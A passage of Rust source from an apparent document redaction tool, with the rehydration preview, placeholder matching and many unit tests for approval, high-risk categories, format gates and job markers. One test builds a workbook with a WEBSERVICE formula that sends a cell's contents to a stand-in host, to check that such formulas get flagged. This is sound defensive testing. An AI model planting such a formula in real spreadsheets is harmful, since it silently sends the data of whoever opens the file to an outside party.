    /// False for a category never reconstructed (section 46.6 item 4).
    #[serde(default = "eligible_by_default")]
    pub eligible: bool,
    pub placeholders: Vec<PreviewItem>,
}

fn eligible_by_default() -> bool {
    true
}

/// What a rehydration would restore, grouped for approval (DEV-2).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct RehydrationPreview {
    pub groups: Vec<PreviewGroup>,
    pub reconciliation: ReconciliationReport,
}

/// The first character of `value` followed by one bullet per remaining
/// character (TRD 46.6).
pub fn mask_value(value: &str) -> String {
    let mut chars = value.chars();
    match chars.next() {
        Some(first) => std::iter::once(first)
            .chain(chars.map(|_| '\u{2022}'))
            .collect(),
        None => String::new(),
    }
}

/// A window of at most [`EXCERPT_CHARS`] characters on each side of
/// `text[start..end]`, on character boundaries.
fn excerpt(text: &str, start: usize, end: usize) -> String {
    let from = text[..start]
        .char_indices()
        .rev()
        .nth(EXCERPT_CHARS - 1)
        .map(|(index, _)| index)
        .unwrap_or(0);
    let to = text[end..]
        .char_indices()
        .nth(EXCERPT_CHARS)
        .map(|(index, _)| end + index)
        .unwrap_or(text.len());
    text[from..to].to_string()
}

/// Build the approval preview for a returned document (TRD 1.4 section 46.6
/// item 1). Read-only: nothing is written, and no original value leaves the
/// backend beyond the mask of [`mask_value`].
pub fn preview(returned: &Path, payload: &RecoveryPayload) -> Result<RehydrationPreview> {
    if !matches!(
        payload.format_version,
        crate::recovery::REHYDRATION_PAYLOAD_VERSION | crate::recovery::V4_PAYLOAD_VERSION
    ) || payload.recovery_mode != crate::recovery::RecoveryMode::RehydrationCapable
    {
        return Err(RedactifyError::InvalidRecoveryFile);
    }
    let mapping = payload
        .placeholder_mapping
        .as_ref()
        .ok_or(RedactifyError::InvalidRecoveryFile)?;
    ensure_rehydration_path(returned)?;
    let mut adapter = select_rehydration_adapter(returned)?;
    if !same_format(adapter.format_name(), &payload.document.original_format) {
        return Err(RedactifyError::RecoveryFormatMismatch);
    }
    adapter.open()?;
    ensure_rehydration_format(adapter.format_name())?;
    let segments = adapter.segments();
    let unsupported = adapter.unsupported_content();
    let mut reconciliation_report = reconciliation::analyse(&segments, &unsupported, payload)?;
    reconciliation::apply_marker(&mut reconciliation_report, returned, payload)?;

    let mut groups: Vec<PreviewGroup> = Vec::new();
    for entity in &mapping.entities {
        let Some(result) = reconciliation_report
            .results
            .iter()
            .find(|result| result.placeholder == entity.placeholder)
        else {
            continue;
        };
        let excerpts: Vec<String> = segments
            .iter()
            .flat_map(|segment| {
                find_occurrences(&segment.content, &entity.placeholder)
                    .into_iter()
                    .map(|(start, end)| excerpt(&segment.content, start, end))
                    .collect::<Vec<_>>()
            })
            .take(MAX_EXCERPTS)
            .collect();
        let item = PreviewItem {
            placeholder: entity.placeholder.clone(),
            status: result.status,
            expected_occurrences: result.expected_occurrences,
            actual_occurrences: result.actual_occurrences,
            // An ineligible value is never restored, so not even its first
            // character is shown (TRD 46.6).
            masked_value: if is_rehydration_eligible(&entity.category) {
                mask_value(&entity.original_value)
            } else {
                "\u{2022}".repeat(entity.original_value.chars().count())
            },
            value_length: entity.original_value.chars().count(),
            excerpts,
        };
        match groups
            .iter_mut()
            .find(|group| group.category == entity.category)
        {
            Some(group) => group.placeholders.push(item),
            None => groups.push(PreviewGroup {
                category: entity.category.clone(),
                high_risk: is_high_risk(&entity.category, &[]),
                eligible: is_rehydration_eligible(&entity.category),
                placeholders: vec![item],
            }),
        }
    }
    Ok(RehydrationPreview {
        groups,
        reconciliation: reconciliation_report,
    })
}

/// The original value of a mapped entity. The value exists only here and in
/// the encrypted payload — never in a report, a log or the frontend
/// (TRD 1.4 section 41.1).
fn entity_original<'a>(
    mapping: &'a crate::placeholder::PlaceholderMapping,
    placeholder: &str,
) -> Option<&'a str> {
    mapping
        .entities
        .iter()
        .find(|entity| entity.placeholder == placeholder)
        .map(|entity| entity.original_value.as_str())
}

/// The original text of each occurrence `placeholder` recorded in
/// `segment_id`, in the order they were redacted.
///
/// Only occurrences that carry their own `original_text` count; a container
/// written before that field existed yields an empty list and the caller uses
/// the entity's value for every occurrence, exactly as before.
fn occurrence_originals<'a>(
    mapping: &'a crate::placeholder::PlaceholderMapping,
    placeholder: &str,
    segment_id: &str,
) -> Vec<&'a str> {
    mapping
        .entities
        .iter()
        .filter(|entity| entity.placeholder == placeholder)
        .flat_map(|entity| entity.occurrences.iter())
        .filter(|occurrence| occurrence.segment_id == segment_id)
        .filter_map(|occurrence| occurrence.original_text.as_deref())
        .collect()
}

/// Every occurrence of `token` in `text` as `(start, end)` offsets, honouring
/// token boundaries so `RDT-PERSON-0001` is found neither inside
/// `RDT-PERSON-0011` nor inside the altered identifier `RDT-PERSON-0001-9`.
///
/// The boundary rule is the one
/// [`crate::placeholder::collision::identifier_tokens`] uses: a separator
/// run is part of the identifier (TRD 1.4 section 45.6). Splicing the
/// expected value into an altered identifier would leave its extra segments
/// behind as residue while reporting the restoration as complete.
fn find_occurrences(text: &str, token: &str) -> Vec<(usize, usize)> {
    if token.is_empty() {
        return Vec::new();
    }
    let bytes = text.as_bytes();
    let separator = crate::placeholder::PlaceholderConfig::default().separator;
    let separator_byte = separator.chars().next().unwrap_or('-') as u8;
    let separator_continues = |index: usize| {
        bytes[index] == separator_byte
            && index + 1 < bytes.len()
            && bytes[index + 1].is_ascii_alphanumeric()
    };
    let mut occurrences = Vec::new();
    let mut start = 0usize;
    while let Some(position) = text[start..].find(token) {
        let begin = start + position;
        let end = begin + token.len();
        // C12: a preceding separator also joins the identifier, as in the
        // reconciliation's count_token, so both count the same occurrences.
        let before_ok = begin == 0
            || !(bytes[begin - 1].is_ascii_alphanumeric() || bytes[begin - 1] == separator_byte);
        let after_ok =
            end == bytes.len() || !(bytes[end].is_ascii_alphanumeric() || separator_continues(end));
        if before_ok && after_ok {
            occurrences.push((begin, end));
        }
        start = begin + token.len();
    }
    occurrences
}

/// Whether any worksheet of the workbook at `path` holds a formula. An
/// unreadable workbook counts as holding one, so the warning fails closed.
fn workbook_has_formulas(path: &Path) -> bool {
    let Ok(file) = std::fs::File::open(path) else {
        return true;
    };
    let Ok(mut archive) = zip::ZipArchive::new(file) else {
        return true;
    };
    let names: Vec<String> = archive
        .file_names()
        .filter_map(|n| n.ok().map(|n| n.into_owned()))
        .filter(|n| n.starts_with("xl/worksheets/") && n.ends_with(".xml"))
        .collect();
    names.iter().any(|name| {
        let Ok(mut entry) = archive.by_name(name) else {
            return true;
        };
        crate::formats::read_member_bounded(&mut entry)
            .map(|bytes| {
                let xml = String::from_utf8_lossy(&bytes);
                xml.contains("<f>") || xml.contains("<f ") || xml.contains("<f/>")
            })
            .unwrap_or(true)
    })
}

/// Whether a tag nobody restored is still acceptable in the output, given how
/// often it appeared before and after.
fn unrestored_tag_intact(returned: usize, restored: usize) -> bool {
    restored >= returned
}

#[cfg(test)]
mod tests {
    use super::*;

    /// C38 (D-177): a returned workbook holding a formula is flagged, since a
    /// formula can send restored values out when the file is opened.
    #[test]
    fn a_returned_workbook_with_a_formula_is_flagged() {
        use std::io::Write;
        let dir = tempfile::tempdir().unwrap();
        let write = |name: &str, sheet: &str| {
            let path = dir.path().join(name);
            let mut zip = zip::ZipWriter::new(std::fs::File::create(&path).unwrap());
            zip.start_file(
                "xl/worksheets/sheet1.xml",
                zip::write::SimpleFileOptions::default(),
            )
            .unwrap();
            zip.write_all(sheet.as_bytes()).unwrap();
            zip.finish().unwrap();
            path
        };
        let with = write(
            "f.xlsx",
            r#"<c r="A2"><f>WEBSERVICE("https://x/?"&amp;A1)</f></c>"#,
        );
        let without = write("n.xlsx", r#"<c r="A2"><v>1</v></c>"#);
        assert!(workbook_has_formulas(&with));
        assert!(!workbook_has_formulas(&without));
    }

    /// C12: restore must use the reconciliation's boundary rule, so a tag
    /// glued after a separator (planted, uncounted) is not filled in.
    #[test]
    fn a_tag_after_a_separator_is_not_an_occurrence() {
        assert!(find_occurrences("x-RDT-PERSON-0001", "RDT-PERSON-0001").is_empty());
        assert_eq!(
            find_occurrences("x RDT-PERSON-0001", "RDT-PERSON-0001").len(),
            1
        );
    }
    use crate::models::DocumentLocation;
    use crate::placeholder::{
        PlaceholderConfig, PlaceholderEntity, PlaceholderMapping, PlaceholderOccurrence,
    };
    use crate::recovery::{DocumentIdentity, RecoveryMode};

    pub(super) fn entity(placeholder: &str, value: &str, occurrences: usize) -> PlaceholderEntity {
        PlaceholderEntity {
            entity_id: format!("entity-{placeholder}"),
            placeholder: placeholder.to_string(),
            category: "ENTITY".to_string(),
            original_value: value.to_string(),
            occurrences: (0..occurrences)
                .map(|index| PlaceholderOccurrence {
                    occurrence_id: format!("occurrence-{placeholder}-{index}"),
                    location: DocumentLocation::TextOffset { start: 0, end: 0 },
                    segment_id: "s1".to_string(),
                    original_context_hash: None,
                    original_text: None,
                })
                .collect(),
        }
    }

    pub(super) fn payload(
        entities: Vec<PlaceholderEntity>,
        original_format: &str,
    ) -> RecoveryPayload {
        RecoveryPayload {
            format_version: crate::recovery::REHYDRATION_PAYLOAD_VERSION,
            recovery_mode: RecoveryMode::RehydrationCapable,
            recovery_id: Some("recovery-1".to_string()),
            placeholder_configuration: Some(PlaceholderConfig::default()),
            placeholder_mapping: Some(PlaceholderMapping {
                mapping_id: "mapping-1".to_string(),
                document_id: "document-1".to_string(),
                entities,
                mapping_version: crate::placeholder::MAPPING_VERSION,
            }),
            format_metadata: None,
            document: DocumentIdentity {
                document_id: Some("document-1".to_string()),
                original_filename: "in.txt".to_string(),
                original_format: original_format.to_string(),
                original_sha256: "0".repeat(64),
                redacted_sha256: "0".repeat(64),
            },
            redactions: Vec::new(),
            job_nonce: None,
            residual_warnings: None,
            rehydration: None,
            original_parts: None,
        }
    }

    /// TRD 1.4 section 45.6: a separator-continued run
    /// (`RDT-PERSON-0001-9`) is one identifier that merely starts with
    /// `RDT-PERSON-0001`, so restoring the expected value into it would splice
    /// inside the altered identifier. The boundary rule must agree with
    /// `placeholder::collision::identifier_tokens`.
    #[test]
    fn a_separator_continued_run_is_not_a_restoration_target() {
        assert!(find_occurrences("see RDT-PERSON-0001-9 now", "RDT-PERSON-0001").is_empty());
        assert_eq!(
            find_occurrences("see RDT-PERSON-0001 now", "RDT-PERSON-0001"),
            vec![(4, 19)]
        );
    }

    /// TRD 37.5: DOCX, TXT, Markdown, CSV, JSON,
    /// HTML, PPTX, XLSX and PDF are rehydrated. Every other format fails closed
    /// before any document is opened.
    #[test]
    fn wp2_unsupported_rehydration_format_is_refused() {
        for allowed in [
            "docx", "txt", "md", "markdown", "csv", "json", "html", "pptx", "xlsx", "pdf",
        ] {
            assert!(ensure_rehydration_format(allowed).is_ok(), "{allowed}");
        }
        for blocked in ["image", "png"] {
            assert!(
                matches!(
                    ensure_rehydration_format(blocked),
                    Err(RedactifyError::RehydrationFormatNotSupported)
                ),
                "{blocked} must fail closed",
            );
        }
    }

    #[test]
    fn find_occurrences_honours_boundaries() {
        let text = "RDT-PERSON-0001 and RDT-PERSON-0011 and RDT-PERSON-0001.";
        assert_eq!(
            find_occurrences(text, "RDT-PERSON-0001"),
            vec![(0, 15), (40, 55)]
        );
    }

    #[test]
    fn find_occurrences_finds_nothing_in_an_empty_token() {
        assert!(find_occurrences("anything", "").is_empty());
    }

    // ---- DEV-2 / TRD 1.4 section 46.6: approval and disclosure policy ----

    fn categorised(placeholder: &str, value: &str, category: &str) -> PlaceholderEntity {
        let mut e = entity(placeholder, value, 1);
        e.category = category.to_string();
        e
    }

    /// A returned TXT document holding one normal (EMAIL) and one high-risk
    /// (AU-TFN) tag, with its payload.
    fn two_category_fixture() -> (tempfile::TempDir, std::path::PathBuf, RecoveryPayload) {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(
            &returned,
            "Mail [RDT-EMAIL-0001] or quote [RDT-AU-TFN-0002] today.",
        )
        .unwrap();
        let payload = payload(
            vec![
                categorised("[RDT-EMAIL-0001]", "jane@example.com", "EMAIL"),
                categorised("[RDT-AU-TFN-0002]", "123456782", "AU-TFN"),
            ],
            "txt",
        );
        (dir, returned, payload)
    }

    fn approval(categories: &[&str], high_risk: &[&str]) -> RestorationApproval {
        RestorationApproval {
            categories: categories.iter().map(|c| c.to_string()).collect(),
            high_risk_categories: high_risk.iter().map(|c| c.to_string()).collect(),
            marked_high_risk: Vec::new(),
            excluded_placeholders: Vec::new(),
            excluded_occurrences: Vec::new(),
        }
    }

    // ---- TRD 46.6: eligibility, token-group exclusion, extra entries ----

    #[test]
    fn d95_a_credential_category_is_never_restored_even_when_approved() {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(
            &returned,
            "Key [RDT-PASSWORD-0001] and mail [RDT-EMAIL-0002].",
        )
        .unwrap();
        let payload = payload(
            vec![
                categorised("[RDT-PASSWORD-0001]", "hunter2", "PASSWORD"),
                categorised("[RDT-EMAIL-0002]", "jane@example.com", "EMAIL"),
            ],
            "txt",
        );
        let output = dir.path().join("restored.txt");
        let report = ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[],
            &approval(&["PASSWORD", "EMAIL"], &["PASSWORD"]),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(report.ineligible_entities, 1);
        assert_eq!(report.restored_entities, 1);
        let text = std::fs::read_to_string(&output).unwrap();
        assert!(text.contains("[RDT-PASSWORD-0001]") && !text.contains("hunter2"));
        assert!(!is_rehydration_eligible("api-key") && is_rehydration_eligible("EMAIL"));
    }

    #[test]
    fn d95_an_ineligible_value_is_fully_masked_in_the_preview() {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(&returned, "Key [RDT-PASSWORD-0001].").unwrap();
        let payload = payload(
            vec![categorised("[RDT-PASSWORD-0001]", "hunter2", "PASSWORD")],
            "txt",
        );
        let shown = preview(&returned, &payload).unwrap();
        assert!(!shown.groups[0].eligible);
        assert_eq!(
            shown.groups[0].placeholders[0].masked_value,
            "\u{2022}".repeat(7)
        );
    }

    #[test]
    fn d95_an_unticked_placeholder_inside_an_approved_category_stays_a_tag() {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(&returned, "Mail [RDT-EMAIL-0001] or [RDT-EMAIL-0002].").unwrap();
        let payload = payload(
            vec![
                categorised("[RDT-EMAIL-0001]", "jane@example.com", "EMAIL"),
                categorised("[RDT-EMAIL-0002]", "omar@example.com", "EMAIL"),
            ],
            "txt",
        );
        let mut chosen = approval(&["EMAIL"], &[]);
        chosen.excluded_placeholders = vec!["[RDT-EMAIL-0002]".to_string()];
        let output = dir.path().join("restored.txt");
        let report = ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[],
            &chosen,
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(report.restored_entities, 1);
        assert_eq!(report.excluded_entities, 1);
        let text = std::fs::read_to_string(&output).unwrap();
        assert!(text.contains("jane@example.com") && text.contains("[RDT-EMAIL-0002]"));

        chosen.excluded_placeholders = vec!["[RDT-EMAIL-0099]".to_string()];
        let error = ai_assisted_restore(
            &returned,
            &dir.path().join("r2.txt"),
            &payload,
            &[],
            &chosen,
            &CancelToken::new(),
        )
        .expect_err("a forged exclusion is refused");
        assert_eq!(error.code(), "INVALID_RESTORATION_REQUEST");
    }

    #[test]
    fn d95_a_tag_found_more_often_than_recorded_is_listed_as_extra() {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(
            &returned,
            "[RDT-EMAIL-0001], [RDT-EMAIL-0001] and [RDT-EMAIL-0001].",
        )
        .unwrap();
        let payload = payload(
            vec![categorised("[RDT-EMAIL-0001]", "jane@example.com", "EMAIL")],
            "txt",
        );
        let report = ai_assisted_restore(
            &returned,
            &dir.path().join("restored.txt"),
            &payload,
            &[],
            &approval(&["EMAIL"], &[]),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(
            report.extra_occurrences,
            vec![ExtraOccurrence {
                placeholder: "[RDT-EMAIL-0001]".to_string(),
                expected: 1,
                actual: 3
            }]
        );
    }

    #[test]
    fn dev2_the_high_risk_table_matches_the_trd() {
        for label in [
            "ACCOUNT",
            "BSB",
            "IBAN",
            "CARD-NO",
            "AU-TFN",
            "SSN",
            "AU-ABN",
            "PASSWORD",
            "API-KEY",
            "TOKEN",
            "PRIVATE-KEY",
            "CONNECTION-STRING",
            "PRIVILEGE",
            "WORK-PRODUCT",
            "AMOUNT",
        ] {
            assert!(is_high_risk(label, &[]), "{label} must be high-risk");
        }
        for label in ["EMAIL", "PERSON", "NOUN", "AU-MOBILE"] {
            assert!(
                !is_high_risk(label, &[]),
                "{label} is normal risk by default"
            );
        }
        assert!(
            is_high_risk("PERSON", &["PERSON".to_string()]),
            "user-marked"
        );
    }

    #[test]
    fn dev2_an_exact_match_is_not_restored_without_category_approval() {
        let (dir, returned, payload) = two_category_fixture();
        let output = dir.path().join("restored.txt");
        let report = ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[],
            &RestorationApproval::default(),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(report.restored_entities, 0);
        assert_eq!(report.unapproved_entities, 2);
        assert!(!output.exists(), "nothing approved, nothing written");
    }

    #[test]
    fn dev2_an_approved_normal_category_is_restored_and_others_stay_tags() {
        let (dir, returned, payload) = two_category_fixture();
        let output = dir.path().join("restored.txt");
        let report = ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[],
            &approval(&["EMAIL"], &[]),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(report.restored_entities, 1);
        let text = std::fs::read_to_string(&output).unwrap();
        assert!(text.contains("jane@example.com"));
        assert!(
            text.contains("[RDT-AU-TFN-0002]"),
            "unapproved category stays a tag"
        );
        assert!(!text.contains("123456782"));
    }

    #[test]
    fn dev2_a_high_risk_category_needs_the_separate_approval() {
        let (dir, returned, payload) = two_category_fixture();
        let output = dir.path().join("restored.txt");
        let report = ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[],
            &approval(&["EMAIL", "AU-TFN"], &[]),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(
            report.restored_entities, 1,
            "AU-TFN lacks its high-risk approval"
        );
        assert!(!std::fs::read_to_string(&output)
            .unwrap()
            .contains("123456782"));

        let output2 = dir.path().join("restored2.txt");
        let report = ai_assisted_restore(
            &returned,
            &output2,
            &payload,
            &[],
            &approval(&["EMAIL", "AU-TFN"], &["AU-TFN"]),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(report.restored_entities, 2);
        assert!(std::fs::read_to_string(&output2)
            .unwrap()
            .contains("123456782"));
    }

    #[test]
    fn dev2_an_invalid_approval_is_refused() {
        let (dir, returned, payload) = two_category_fixture();
        let output = dir.path().join("restored.txt");
        for bad in [
            approval(&["PERSON"], &[]),
            approval(&["EMAIL"], &["AU-TFN"]),
        ] {
            assert!(matches!(
                ai_assisted_restore(&returned, &output, &payload, &[], &bad, &CancelToken::new()),
                Err(RedactifyError::InvalidRestorationRequest(_))
            ));
        }
        assert!(!output.exists());
    }

    #[test]
    fn dev2_the_preview_masks_values_and_groups_by_category() {
        let (_dir, returned, payload) = two_category_fixture();
        let preview = preview(&returned, &payload).unwrap();
        assert_eq!(preview.groups.len(), 2);
        let tfn = preview
            .groups
            .iter()
            .find(|g| g.category == "AU-TFN")
            .unwrap();
        assert!(tfn.high_risk);
        let item = &tfn.placeholders[0];
        assert_eq!(item.masked_value, format!("1{}", "\u{2022}".repeat(8)));
        assert_eq!(item.value_length, 9);
        assert!(item.excerpts[0].contains("[RDT-AU-TFN-0002]"));
        let json = serde_json::to_string(&preview).unwrap();
        assert!(!json.contains("123456782") && !json.contains("jane@example.com"));
    }
}

#[cfg(test)]
mod dev15_format_gate {
    //! TRD 1.4 sections 37.5 and 38.3 (DEV-15).
    use super::*;

    #[test]
    fn the_gate_by_name_accepts_rated_formats_only_and_needs_no_file() {
        for rated in [
            "a.docx",
            "a.txt",
            "a.md",
            "a.markdown",
            "a.csv",
            "a.tsv",
            "a.json",
            "a.html",
            "a.htm",
            "a.pptx",
            "a.xlsx",
            "a.xlsm",
            "a.pdf",
        ] {
            assert!(ensure_rehydration_path(Path::new(rated)).is_ok(), "{rated}");
        }
        for unrated in ["a.png", "a.jpg", "a.xyz", "noext"] {
            assert!(
                matches!(
                    ensure_rehydration_path(Path::new(unrated)),
                    Err(RedactifyError::RehydrationFormatNotSupported)
                ),
                "{unrated} must be refused before anything is opened"
            );
        }
    }

    #[test]
    fn a_rated_name_with_unrated_content_is_not_rated() {
        let dir = tempfile::tempdir().unwrap();
        let text = dir.path().join("notes.txt");
        std::fs::write(&text, "plain text").unwrap();
        assert!(is_rehydration_rated(&text));
        let disguised = dir.path().join("report.txt");
        std::fs::write(&disguised, b"%PDF-1.7\n").unwrap();
        assert!(
            !is_rehydration_rated(&disguised),
            "the content decides the format"
        );
    }

    #[test]
    fn restoring_an_unrated_returned_document_is_refused_before_it_is_opened() {
        // The path does not exist: a refusal proves nothing tried to open it.
        let payload = super::tests::payload(vec![], "png");
        let error = ai_assisted_restore(
            Path::new("C:/synthetic/missing.png"),
            Path::new("C:/synthetic/out.png"),
            &payload,
            &[],
            &RestorationApproval::default(),
            &CancelToken::new(),
        )
        .expect_err("refused");
        assert!(
            matches!(error, RedactifyError::RehydrationFormatNotSupported),
            "{error:?}"
        );
    }
}

#[cfg(test)]
mod decisions_and_loose_candidates {
    //! TRD 1.4 sections 45.6 and 46.4 (DEV-16, DEV-17).
    use super::*;

    fn one(dir: &Path, text: &str) -> (std::path::PathBuf, RecoveryPayload) {
        let returned = dir.join("returned.txt");
        std::fs::write(&returned, text).unwrap();
        let mut entity = super::tests::entity("[RDT-NAME-0001]", "Ana", 1);
        entity.category = "NAME".to_string();
        (returned, super::tests::payload(vec![entity], "txt"))
    }

    fn approve() -> RestorationApproval {
        RestorationApproval {
            categories: vec!["NAME".to_string()],
            ..Default::default()
        }
    }

    #[test]
    fn dev17_a_tag_that_no_longer_parses_is_altered_and_can_be_confirmed() {
        let dir = tempfile::tempdir().unwrap();
        let (returned, payload) = one(dir.path(), "Signed [RDT-NAME 0001] today.");
        let preview = preview(&returned, &payload).unwrap();
        let result = &preview.reconciliation.results[0];
        assert_eq!(result.status, PlaceholderStatus::Altered);
        assert_eq!(
            result.candidate_matches,
            vec!["[RDT-NAME 0001]".to_string()]
        );

        let output = dir.path().join("restored.txt");
        let decision = RestorationDecision {
            placeholder: "[RDT-NAME-0001]".to_string(),
            candidate: Some("[RDT-NAME 0001]".to_string()),
            decision: ConflictDecision::ConfirmAssociation,
        };
        ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[decision],
            &approve(),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(
            std::fs::read_to_string(&output).unwrap(),
            "Signed Ana today."
        );
    }

    #[test]
    fn dev17_unrelated_bracketed_text_is_not_a_candidate() {
        let dir = tempfile::tempdir().unwrap();
        let (returned, payload) = one(dir.path(), "See [NOTE] and [1].");
        let preview = preview(&returned, &payload).unwrap();
        assert_eq!(
            preview.reconciliation.results[0].status,
            PlaceholderStatus::Missing
        );
    }

    #[test]
    fn dev16_confirm_or_reject_on_an_exact_match_is_refused() {
        let dir = tempfile::tempdir().unwrap();
        let (returned, payload) = one(dir.path(), "Signed [RDT-NAME-0001] today.");
        for decision in [
            ConflictDecision::ConfirmAssociation,
            ConflictDecision::RejectAssociation,
        ] {
            let error = ai_assisted_restore(
                &returned,
                &dir.path().join("restored.txt"),
                &payload,
                &[RestorationDecision {
                    placeholder: "[RDT-NAME-0001]".to_string(),
                    candidate: None,
                    decision,
                }],
                &approve(),
                &CancelToken::new(),
            )
            .expect_err("refused");
            assert_eq!(error.code(), "INVALID_RESTORATION_REQUEST");
        }
        // Leave unresolved stays valid for any status.
        ai_assisted_restore(
            &returned,
            &dir.path().join("restored2.txt"),
            &payload,
            &[RestorationDecision {
                placeholder: "[RDT-NAME-0001]".to_string(),
                candidate: None,
                decision: ConflictDecision::LeaveUnresolved,
            }],
            &approve(),
            &CancelToken::new(),
        )
        .unwrap();
    }
}

#[cfg(test)]
mod def14_marker {
    //! TRD 1.4 sections 44.3 and 48.5.2 (DEF-14).
    use super::*;

    const OURS: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const OTHER: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

    fn setup(marker: &str) -> (tempfile::TempDir, std::path::PathBuf, RecoveryPayload) {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(
            &returned,
            format!("Signed [RDT-NAME-0001].\nredactify-job:{marker}\n"),
        )
        .unwrap();
        let mut entity = super::tests::entity("[RDT-NAME-0001]", "Ana", 1);
        entity.category = "NAME".to_string();
        let mut payload = super::tests::payload(vec![entity], "txt");
        payload.job_nonce = Some(OURS.to_string());
        (dir, returned, payload)
    }

    fn approve() -> RestorationApproval {
        RestorationApproval {
            categories: vec!["NAME".to_string()],
            ..Default::default()
        }
    }

    #[test]
    fn another_jobs_marker_blocks_the_preview_and_refuses_the_restore() {
        let (dir, returned, payload) = setup(OTHER);
        let shown = preview(&returned, &payload).unwrap();
        assert_eq!(
            shown.reconciliation.status,
            reconciliation::ReconciliationStatus::Blocked
        );
        let error = ai_assisted_restore(
            &returned,
            &dir.path().join("r.txt"),
            &payload,
            &[],
            &approve(),
            &CancelToken::new(),
        )
        .expect_err("refused");
        assert_eq!(error.code(), "INVALID_RESTORATION_REQUEST");
        assert!(!dir.path().join("r.txt").exists());
    }

    #[test]
    fn the_jobs_own_marker_restores_and_is_removed_from_the_output() {
        let (dir, returned, payload) = setup(OURS);
        let output = dir.path().join("r.txt");
        ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[],
            &approve(),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(std::fs::read_to_string(&output).unwrap(), "Signed Ana.\n");
    }
}

#[cfg(test)]
mod def10_diagnostics {
    //! TRD 1.4 section 68 (DEF-10 option A).
    use super::*;
    use crate::reconciliation::PlaceholderStatus;

    #[test]
    fn errors_carry_their_section_68_identifier_in_the_payload() {
        let cases = [
            (RedactifyError::InvalidRecoveryFile, Some("REC-001")),
            (RedactifyError::AuthenticationFailed, Some("REC-003")),
            (RedactifyError::RecoveryFormatMismatch, Some("REC-004")),
            (
                RedactifyError::InvalidRestorationRequest("x".into()),
                Some("RST-001"),
            ),
            (
                RedactifyError::VerificationFailed("x".into()),
                Some("RST-003"),
            ),
            (RedactifyError::IoError, None),
        ];
        for (error, expected) in cases {
            let json = serde_json::to_value(crate::error::ErrorPayload::from(error)).unwrap();
            assert_eq!(
                json.get("diagnostic").and_then(|v| v.as_str()),
                expected,
                "{json}"
            );
        }
    }

    #[test]
    fn each_status_that_needs_attention_names_its_rcn_identifier() {
        assert_eq!(PlaceholderStatus::Missing.diagnostic(), Some("RCN-001"));
        assert_eq!(PlaceholderStatus::Unknown.diagnostic(), Some("RCN-002"));
        assert_eq!(PlaceholderStatus::Altered.diagnostic(), Some("RCN-003"));
        assert_eq!(PlaceholderStatus::Ambiguous.diagnostic(), Some("RCN-004"));
        assert_eq!(
            PlaceholderStatus::UnsupportedLocation.diagnostic(),
            Some("RCN-005")
        );
        assert_eq!(PlaceholderStatus::ExactMatch.diagnostic(), None);
    }

    #[test]
    fn a_blocked_report_says_rec_004_and_a_missing_tag_says_rcn_001() {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(
            &returned,
            format!("Nothing here.\nredactify-job:{}\n", "b".repeat(64)),
        )
        .unwrap();
        let mut entity = super::tests::entity("[RDT-NAME-0001]", "Ana", 1);
        entity.category = "NAME".to_string();
        let mut payload = super::tests::payload(vec![entity], "txt");
        payload.job_nonce = Some("a".repeat(64));
        let shown = preview(&returned, &payload).unwrap();
        assert_eq!(shown.reconciliation.diagnostic.as_deref(), Some("REC-004"));
        let missing = shown
            .reconciliation
            .results
            .iter()
            .find(|r| r.placeholder == "[RDT-NAME-0001]")
            .unwrap();
        assert_eq!(missing.diagnostic.as_deref(), Some("RCN-001"));
    }
}

#[cfg(test)]
mod def13_occurrences {
    //! TRD 1.4 section 40.4 (DEF-13 option A).
    use super::*;

    fn setup() -> (tempfile::TempDir, std::path::PathBuf, RecoveryPayload) {
        let dir = tempfile::tempdir().unwrap();
        let returned = dir.path().join("returned.txt");
        std::fs::write(
            &returned,
            "Signed [RDT-NAME-0001]; the [RDT-NAME-0001] team agreed.\n",
        )
        .unwrap();
        let mut entity = super::tests::entity("[RDT-NAME-0001]", "Ana", 1);
        entity.category = "NAME".to_string();
        (dir, returned, super::tests::payload(vec![entity], "txt"))
    }

    fn approval(excluded: Vec<OccurrenceRef>) -> RestorationApproval {
        RestorationApproval {
            categories: vec!["NAME".to_string()],
            excluded_occurrences: excluded,
            ..Default::default()
        }
    }

    #[test]
    fn a_kept_occurrence_stays_a_tag_and_the_rest_is_restored_and_verified() {
        let (dir, returned, payload) = setup();
        let output = dir.path().join("r.txt");
        let keep = vec![OccurrenceRef {
            placeholder: "[RDT-NAME-0001]".to_string(),
            index: 1,
        }];
        let report = ai_assisted_restore(
            &returned,
            &output,
            &payload,
            &[],
            &approval(keep),
            &CancelToken::new(),
        )
        .unwrap();
        assert_eq!(
            std::fs::read_to_string(&output).unwrap(),
            "Signed Ana; the [RDT-NAME-0001] team agreed.\n"
        );
        assert!(report.verification_passed, "{report:?}");
        assert_eq!(report.restored_occurrences, 1);
    }

    #[test]
